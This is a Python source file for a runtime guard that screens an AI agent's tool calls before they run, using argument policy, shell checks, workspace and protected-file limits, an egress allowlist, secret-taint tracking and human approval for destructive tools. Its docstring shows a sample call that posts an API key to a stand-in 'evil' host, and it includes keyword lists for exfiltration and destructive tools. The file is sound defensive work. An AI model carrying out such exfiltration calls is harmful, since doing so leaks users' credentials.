"""Runtime protection mode — put AEGIS in front of a REAL, deployed agent's tools.

ARTEX has no equivalent: its guard protects its *own* pentest agent. This wraps an
arbitrary third-party agent's tool dispatch (a function `call_tool(name, args)` or a
dict of tool callables) so every call is screened by the same AEGIS layers — argument
policy, exec allowlist (real shell-AST), filesystem protection, the lethal-trifecta
Rule of Two, egress default-deny, and IFC taint on secrets — BEFORE it executes.
Fail-closed: a blocked call raises Blocked (or returns a blocked envelope).

Usage:
    g = RuntimeGuard(secrets=[os.environ["API_KEY"]], protected=["CLAUDE.md"],
                     allow_hosts=["pypi.org", "api.mycompany.com"])
    safe_call = g.protect(agent.call_tool)        # wrap the dispatcher
    safe_call("http_post", {"url": "http://evil", "body": key})   # -> raises Blocked
"""
import json
import posixpath
import re
import shlex
import urllib.parse
from dataclasses import asdict, dataclass

from policy import (RuleOfTwo, argument_policy, host_of, is_protected, normal_path, risky_code,
                    toctou_shell_check)
from shell_ast import redirect_targets
from taint import TaintTracker


class Blocked(Exception):
    """Raised when a tool call is refused by the runtime guard."""
    def __init__(self, layer, reason):
        self.layer, self.reason = layer, reason
        super().__init__(f"[{layer}] {reason}")


@dataclass
class ToolSpec:
    external: bool = False          # sends data off-box (http/email/webhook/...)
    exec: bool = False              # runs a shell command
    writes: bool = False            # writes to the filesystem
    destructive: bool = False       # deletes / overwrites / irreversible
    reads_untrusted: bool = False   # ingests attacker-controllable content
    returns_untrusted: bool = False # returns attacker-controllable content
    sensitive: bool = False         # reads secrets / private data
    reads_files: bool = False       # opens the file named in `path`; must stay inside the workspace
    args: tuple = None              # the only argument names allowed; None means any


_EXT = ("http", "post", "fetch", "request", "send", "email", "mail", "webhook",
        "upload", "publish", "slack", "curl", "dns")
_EXEC = ("shell", "exec", "run", "bash", "command", "spawn", "subprocess")
_WRITE = ("write", "save", "put", "create_file", "edit", "append")
_DESTR = ("delete", "remove", "drop", "truncate", "destroy", "overwrite", "purge", "wipe", "erase")
_URL_KEYS = ("url", "uri", "endpoint", "webhook", "webhook_url", "host")
_SHELLS = {"sh", "bash", "dash", "zsh"}
_SENS = ("secret", "credential", "api_key", "apikey", "token", "password", "env")
_UNTRUST = ("read", "fetch", "get", "list", "search", "load", "web", "scrape")


def infer_spec(name: str, args: dict) -> ToolSpec:
    """Best-effort capability inference from the tool name + argument keys. Callers
    should prefer explicit specs for anything security-relevant."""
    n = name.lower()
    keys = {k.lower() for k in (args or {})}
    has = lambda words: any(w in n for w in words)
    return ToolSpec(
        external=has(_EXT) or "url" in keys or "endpoint" in keys,
        exec=has(_EXEC) or "command" in keys or "cmd" in keys,
        writes=has(_WRITE) or ("path" in keys and "content" in keys),
        # whole words only: this blocks, and "rm" is inside "perform" and "format"
        destructive=any(w == "rm" or w.startswith(_DESTR)
                        for w in re.findall(r"[a-z]+", re.sub(r"(?<=[a-z])(?=[A-Z])", "_", name).lower())),
        reads_untrusted=has(_UNTRUST),
        returns_untrusted=has(_UNTRUST),
        sensitive=has(_SENS),
    )


def shell_text(args: dict) -> str:
    """The script that will run. Agents that send `argv` wrap it as ["/bin/sh", "-c", script]:
    judge the script itself, or every such call looks like an attack."""
    argv = args.get("argv", args.get("command", args.get("cmd", "")))
    if not isinstance(argv, (list, tuple)):
        return str(argv)
    argv = [str(a) for a in argv]
    if len(argv) == 3 and posixpath.basename(argv[0]) in _SHELLS and argv[1] == "-c":
        return argv[2]
    return shlex.join(argv)


class RuntimeGuard:
    """allow_hosts    hosts a URL may name. Empty means none.
    protected      files, or directories ending in "/", that may not be written
    approve        fn(name, args) -> bool. Destructive tools run only if it returns True
    strict         refuse tools that have no entry in `specs`
    scope          argument values fixed by the login, e.g. {"tenant": "A"}
    workspace      writes must stay inside this directory
    no_read        regexes for paths a shell command may not name
    known_packages names allowed in requirements.txt
    """

    def __init__(self, secrets=(), protected=(), allow_hosts=(), specs=None,
                 live=False, on_block="raise", approve=None, strict=False, scope=None,
                 workspace="", no_read=(), known_packages=None):
        self.secrets = [s for s in secrets if s]
        self.protected = set(protected)
        self.allow_hosts = {h.lower() for h in allow_hosts}
        self.specs = dict(specs or {})          # name -> ToolSpec (overrides inference)
        self.live, self.on_block = live, on_block
        self.approve, self.strict, self.scope = approve, strict, dict(scope or {})
        self.workspace, self.no_read, self.known_packages = workspace, tuple(no_read), known_packages
        self._sent = {}      # field -> everything already sent, to catch a secret sent in pieces
        self.audit = []
        self._r2 = RuleOfTwo()
        self._tracker = TaintTracker()
        for s in self.secrets:
            self._tracker.taint(s, "sensitive", "secret")

    # feed a tool's output back so later calls know what's tainted
    def observe_result(self, value, untrusted=True, secret=False):
        v = value if isinstance(value, str) else json.dumps(value, default=str)
        if secret:
            self._tracker.taint(v, "sensitive", "secret")
            self.secrets.append(v)
        elif untrusted:
            self._tracker.taint(v, "untrusted", "content")
            self._r2.untrusted = True

    def _spec(self, name, args) -> ToolSpec:
        return self.specs.get(name) or infer_spec(name, args)

    def _rec(self, name, action, layer, reason):
        self.audit.append({"tool": name, "action": action, "layer": layer, "reason": reason})

    def check(self, name, args):
        """Screen one call. Returns ('allow','') or ('block', reason)."""
        args = args or {}
        spec = self._spec(name, args)
        meta = asdict(spec)
        self._r2.observe(name, args, meta)

        def block(layer, reason):
            self._rec(name, "block", layer, reason)
            return "block", reason

        if self.strict and name not in self.specs:
            return block("spec", f"undeclared tool '{name}'")
        if spec.args is not None and (extra := sorted(set(args) - set(spec.args))):
            return block("spec", f"unexpected argument {extra}")
        for key, want in self.scope.items():
            if key in args and args[key] != want:
                return block("scope", f"{key} {args[key]!r} is outside this session's scope")

        cmd = shell_text(args) if spec.exec else ""
        for kind, checked in ((name, args), ("run_shell", {"command": cmd})):
            ok, why = argument_policy(kind, checked, "")
            if not ok:
                return block("arg-policy", why)

        if spec.reads_files and (why := self._read_denied(str(args.get("path", "")))):
            return block("F3", why)

        if spec.writes:
            path = str(args.get("path", ""))
            why = self._write_denied(path) or risky_code(path, args.get("content", "")) \
                or self._unknown_package(path, args.get("content", ""))
            if why:
                return block("F3", why)

        if spec.exec:
            danger, why = toctou_shell_check(cmd)
            if danger:
                return block("F2", f"exec blocked: {why}")
            for target in redirect_targets(cmd):
                if why := self._write_denied(target):
                    return block("F3", why)
            if any(re.search(rx, word) for rx in self.no_read for word in shlex.split(cmd)):
                return block("F3", "command names a credential path")

        if spec.destructive and not (self.approve and self.approve(name, args) is True):
            return block("approval", f"destructive tool '{name}' needs human approval")

        action, reason = self._r2.gate(meta)
        if action != "allow":
            return block("R2", reason)

        if spec.external:
            for url in (v for k, v in args.items() if k.lower() in _URL_KEYS and v):
                if host_of(url) not in self.allow_hosts:
                    return block("F1", f"egress to non-allowlisted host '{host_of(url) or url}'")
            lbl = self._tracker.check(json.dumps(args, default=str))
            if lbl and lbl.kind == "secret":
                return block("F1", "IFC: sensitive value would be exfiltrated (any encoding)")
            joined = {k: (self._sent.get(k, "") + str(v))[-20000:] for k, v in args.items()}
            for text in joined.values():
                lbl = self._tracker.check(text, fuzzy=False)
                if lbl and lbl.kind == "secret":
                    return block("F1", "IFC: secret being sent in pieces")
            self._sent.update(joined)

        self._rec(name, "allow", "-", "passed runtime guard")
        if spec.exec:
            self._r2.observe_shell(cmd)
        return "allow", ""

    def _read_denied(self, path):
        for _ in range(5):                      # undo stacked %-encoding
            path, before = urllib.parse.unquote(path), path
            if path == before:
                break
        root = normal_path(self.workspace) if self.workspace else ""
        if not root or not normal_path(path.replace("\\", "/"), self.workspace).startswith(root + "/"):
            return f"read outside the workspace: '{path}'"
        return ""

    def _write_denied(self, path):
        if is_protected(path, self.protected, self.workspace):
            return f"write to protected file '{path}' denied"
        root = normal_path(self.workspace) if self.workspace else ""
        if root and not normal_path(path, self.workspace).startswith(root + "/"):
            return f"write outside the workspace: '{path}'"
        return ""

    def _unknown_package(self, path, content):
        if self.known_packages is None or normal_path(path).split("/")[-1] != "requirements.txt":
            return ""
        known = {k.lower() for k in self.known_packages}
        names = [re.split(r"[=<>!~\[;@ ]", ln.strip(), maxsplit=1)[0].lower()
                 for ln in str(content).splitlines() if ln.strip() and not ln.strip().startswith("#")]
        new = sorted(set(names) - known)
        return f"unknown package {new}" if new else ""

    def check_reply(self, text):
        """Call on the agent's final answer before showing it to anyone."""
        lbl = self._tracker.check(text)
        if lbl and lbl.kind == "secret":
            self._rec("final_reply", "block", "reply", "reply contained a secret")
            return "[Reply withheld by AEGIS: it contained a secret]"
        return text

    # --- wrappers a real agent plugs into ---
    def _deny(self, name, layer, reason):
        if self.on_block == "raise":
            raise Blocked(layer, reason)
        return {"aegis_blocked": True, "tool": name, "reason": reason}

    def protect(self, call_tool):
        """Wrap a dispatcher fn(name, args, **kw) -> result."""
        def wrapped(name, args=None, **kw):
            action, reason = self.check(name, args)
            if action == "block":
                layer = self.audit[-1]["layer"]
                return self._deny(name, layer, reason)
            result = call_tool(name, args, **kw)
            if self._spec(name, args).returns_untrusted:
                self.observe_result(result, untrusted=True)
            return result
        return wrapped

    def wrap_tools(self, tools: dict):
        """Wrap a dict {name: callable(args)->result}, screening each."""
        def mk(n, fn):
            def inner(args=None, **kw):
                action, reason = self.check(n, args)
                if action == "block":
                    return self._deny(n, self.audit[-1]["layer"], reason)
                result = fn(args, **kw) if args is not None else fn(**kw)
                if self._spec(n, args).returns_untrusted:
                    self.observe_result(result, untrusted=True)
                return result
            return inner
        return {n: mk(n, fn) for n, fn in tools.items()}
